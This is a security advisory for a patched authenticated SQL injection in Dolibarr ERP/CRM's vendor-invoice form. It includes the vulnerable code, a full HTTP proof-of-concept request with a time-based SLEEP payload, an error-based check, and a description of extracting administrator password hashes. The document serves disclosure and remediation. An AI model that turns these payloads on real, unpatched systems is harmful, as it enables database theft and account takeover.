# Authenticated SQL Injection in Dolibarr ERP/CRM ≤ 14.0.1 via `cond_reglement_id`

| | |
|---|---|
| **Product** | Dolibarr ERP/CRM |
| **Vendor** | Dolibarr (https://www.dolibarr.org) |
| **Affected versions** | 14.0.1 and earlier (confirmed on 13.0.4 and 14.0.1) |
| **Fixed version** | 14.0.2 |
| **Vulnerability type** | SQL Injection (CWE-89) |
| **Attack vector** | Remote, authenticated (low privilege) |
| **CVSS 3.1** | 8.8 High, `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` |
| **CVE** | Pending |
| **Discovered by** | Hains Jojo |

## Summary

Dolibarr ERP/CRM 14.0.1 and earlier versions are vulnerable to SQL injection through the `cond_reglement_id` parameter in `fourn/facture/card.php`. Any authenticated user who can create vendor (supplier) invoices can run arbitrary SQL against the Dolibarr database. That includes reading every table, such as user logins and password hashes, and modifying or deleting data.

## Details

When a vendor invoice is created (`action=add`), `htdocs/fourn/facture/card.php` reads the payment-terms ID without a type filter:

```php
$object->cond_reglement_id = GETPOST('cond_reglement_id');
```

`FactureFournisseur::create()` in `htdocs/fourn/class/fournisseur.facture.class.php` then concatenates the value directly into an INSERT statement:

```php
$sql .= ", ".($this->cond_reglement_id > 0 ? $this->cond_reglement_id : "null");
```

A value such as `1 AND SLEEP(5)` passes the `> 0` check and ends up in the query unchanged.

## Proof of Concept

1. Log in as a low-privileged user who has permission to create vendor invoices.
2. Go to **Billing | Payment → Vendor invoices → New invoice**, fill in the form, and intercept the **Create draft** request.
3. Set `cond_reglement_id` to an injection payload.

**Error-based check:** a trailing quote (`cond_reglement_id=1'`) makes the page return a MySQL syntax error.

**Time-based check:**

```http
POST /dolibarr/fourn/facture/card.php HTTP/1.1
Host: <target>
Content-Type: application/x-www-form-urlencoded
Cookie: DOLSESSID_<...>=<session>

token=<csrf_token>&action=add&origin=&originid=&socid=1&ref_supplier=1213&type=0&label=&re=09%2F03%2F2021&reday=03&remonth=09&reyear=2021&ech=09%2F03%2F2021&echday=03&echmonth=09&echyear=2021&cond_reglement_id=1 AND SLEEP(5)&mode_reglement_id=&note_public=&note_private=&bouton=Create+draft
```

The response is delayed by about 5 seconds.

**Data extraction:** MySQL error messages are shown in the page, so an error-based payload such as `GTID_SUBSET()` returns query results directly in the response. This was used to list the tables in `INFORMATION_SCHEMA` and to read `llx_user.login` and `llx_user.pass_crypted` (bcrypt hashes) for the administrator account. The whole process can be automated with sqlmap.

Tested on Ubuntu 20.04.1, MySQL 8.0, Dolibarr 14.0.1 and 13.0.4.

## Impact

An authenticated, low-privileged user can:

- read any data in the Dolibarr database, including credential hashes of administrator accounts, which can lead to privilege escalation once cracked;
- modify or delete data in the database.

## Fix

The vendor fixed the issue in commit [`2e3b6b2fc8`](https://github.com/Dolibarr/dolibarr/commit/2e3b6b2fc8022df39600de4902ec302e5c2200c5). The commit casts `cond_reglement_id`, `mode_reglement_id` and `fac_replacement` to integers (`GETPOST(..., 'int')`). The fix shipped in [Dolibarr 14.0.2](https://github.com/Dolibarr/dolibarr/releases/tag/14.0.2).

**Remediation:** upgrade to Dolibarr 14.0.2 or later. The 13.0.x branch did not receive this fix, so 13.x users should upgrade.

## Timeline

| Date | Event |
|---|---|
| 2021-09-03 | Reported to the Dolibarr project lead by email with full PoC |
| 2021-09-03 | Vendor confirmed the vulnerability (not previously reported) and committed the fix |
| 2021-09-13 | Dolibarr 14.0.2 released with the fix |
| 2026-11-27 | CVE ID requested from MITRE; advisory published |

## References

- Fix commit: https://github.com/Dolibarr/dolibarr/commit/2e3b6b2fc8022df39600de4902ec302e5c2200c5
- Fixed release: https://github.com/Dolibarr/dolibarr/releases/tag/14.0.2
